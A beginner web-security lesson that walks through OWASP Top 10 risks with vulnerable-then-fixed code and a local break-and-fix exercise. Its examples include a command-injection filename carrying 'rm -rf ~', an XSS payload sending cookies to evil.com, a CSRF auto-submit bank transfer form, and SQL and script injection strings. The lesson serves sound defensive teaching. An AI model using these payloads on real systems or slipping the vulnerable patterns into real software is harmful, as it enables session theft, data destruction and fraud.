Security isn't a feature you add at the end. It's a habit applied to every line. The **OWASP Top 10** lists the most critical web application risks. This lesson covers the ones beginners (and AI code generators) most often get wrong, and how to break and then fix each one.

## 1. Injection (SQL, commands)

You met SQL injection in week 10. The rule generalizes: **never build code from strings that contain user input.**

```python
# Command injection
import os, subprocess
os.system(f"convert {filename} out.png")        # filename = "x.png; rm -rf ~"
subprocess.run(["convert", filename, "out.png"]) # SAFE: arguments are passed as a list, with no shell
```

The fix is always the same: parameterize (`?` placeholders, argument lists). Never escape by hand.

## 2. Cross-site scripting (XSS)

The attacker gets their JavaScript to run **in other users' browsers on your site**, where it can steal sessions, act as the user or deface the page.

```javascript
// VULNERABLE: a comment containing <img src=x onerror="fetch('https://evil.com?c='+document.cookie)">
commentDiv.innerHTML = comment.text;

// SAFE
commentDiv.textContent = comment.text;
```

Defenses:
- Use **escaping by default**: Jinja's `{{ }}`, React's `{}`, and `textContent`.
- Be suspicious of `innerHTML`, `|safe`, `dangerouslySetInnerHTML` and `eval`.
- Use **HttpOnly** cookies, so scripts can't read the session.
- Add a **Content-Security-Policy** header that restricts where scripts can load from. This very website runs under a strict CSP when hosted on Claude.

## 3. Broken access control (OWASP's #1)

- **IDOR**: `/invoice/1043` changed to `/invoice/1044` shows someone else's invoice. Check ownership on **every** request (week 10).
- Hiding the "Admin" button isn't protection. The server must check the role on the admin **route**.
- Never trust IDs, roles or prices that come from the client.

## 4. Cross-site request forgery (CSRF)

You're logged in to your bank. Another site you visit contains:

```html
<form action="https://bank.com/transfer" method="post">
  <input name="to" value="attacker"><input name="amount" value="1000">
</form>
<script>document.forms[0].submit()</script>
```

Your browser sends your bank cookie along with that request! Defenses: **SameSite=Lax/Strict cookies** (a modern default), **CSRF tokens** (a random value in each form that the server checks, which Flask-WTF and Django provide), and never changing state on GET.

## 5. Authentication failures

These are covered in week 10: slow salted hashes, rate limiting, generic error messages, secure session cookies and 2FA.

## 6. Secrets in code

```python
API_KEY = "sk_live_9f8a…"        # committed to GitHub = leaked within minutes (bots scan GitHub)
```

```python
import os
API_KEY = os.environ["API_KEY"]  # set in .env locally (and .env is in .gitignore!), and in your host's settings
```

If a secret is ever committed, **rotate it** (revoke it and create a new one). Deleting it in a later commit doesn't remove it from Git history.

## 7. Vulnerable dependencies

Your app is mostly other people's code. Run `npm audit` and `pip-audit`, keep packages updated, and be wary of typo-named packages (`reqeusts`). Enable Dependabot on GitHub.

## 8. Security misconfiguration

- Debug mode on in production (Flask's debugger lets visitors **run code** on your server!).
- Detailed error pages that reveal stack traces.
- Default passwords, open admin panels, permissive CORS (`Access-Control-Allow-Origin: *` with credentials).

## The exercise: break it, then fix it

Build a tiny Flask app with:
1. a search box that runs `f"SELECT … WHERE name = '{q}'"`, then **extract all users** with `' OR 1=1 --`;
2. a comment wall that renders comments with `|safe`, then post `<script>alert(document.cookie)</script>`.

Then fix both, and write a regression test for each. Do this **only on your own local app**. Attacking systems you don't own is illegal.

## A security checklist for every project (and every AI-written PR)

- [ ] All SQL is parameterized. No `f"…{input}…"` in queries or shell commands.
- [ ] Output is escaped. No `innerHTML` or `|safe` on user data.
- [ ] Every route checks authentication **and** authorization (ownership).
- [ ] Passwords use bcrypt, scrypt or argon2. Sessions are HttpOnly, Secure and SameSite.
- [ ] State changes only happen through POST, PUT, PATCH or DELETE, with CSRF protection.
- [ ] No secrets in the repo. `.env` is in `.gitignore`.
- [ ] Input is validated on the server (type, length, range, allow-lists).
- [ ] Debug is off and errors are generic in production. Dependencies are audited.

:::takeaways
- Injection: never build code from strings. Parameterize.
- XSS: escape by default and avoid innerHTML with user data. Add CSP and HttpOnly cookies.
- Access control: check ownership on every request on the server.
- CSRF: use SameSite cookies, tokens and no GET mutations. Keep secrets in environment variables, and rotate any that leak.
:::

## Check yourself

??? Is hiding the "Delete user" button from non-admins enough protection?
No. Anyone can send the request directly, so the server must check the role on the route.

??? Why are SameSite cookies a CSRF defense?
The browser doesn't attach them to requests triggered by other sites (with Strict, or with Lax for POSTs).

??? You accidentally pushed an API key and deleted it in the next commit. Are you safe?
No. It's still in Git history and may already have been scraped. Revoke and rotate the key immediately.
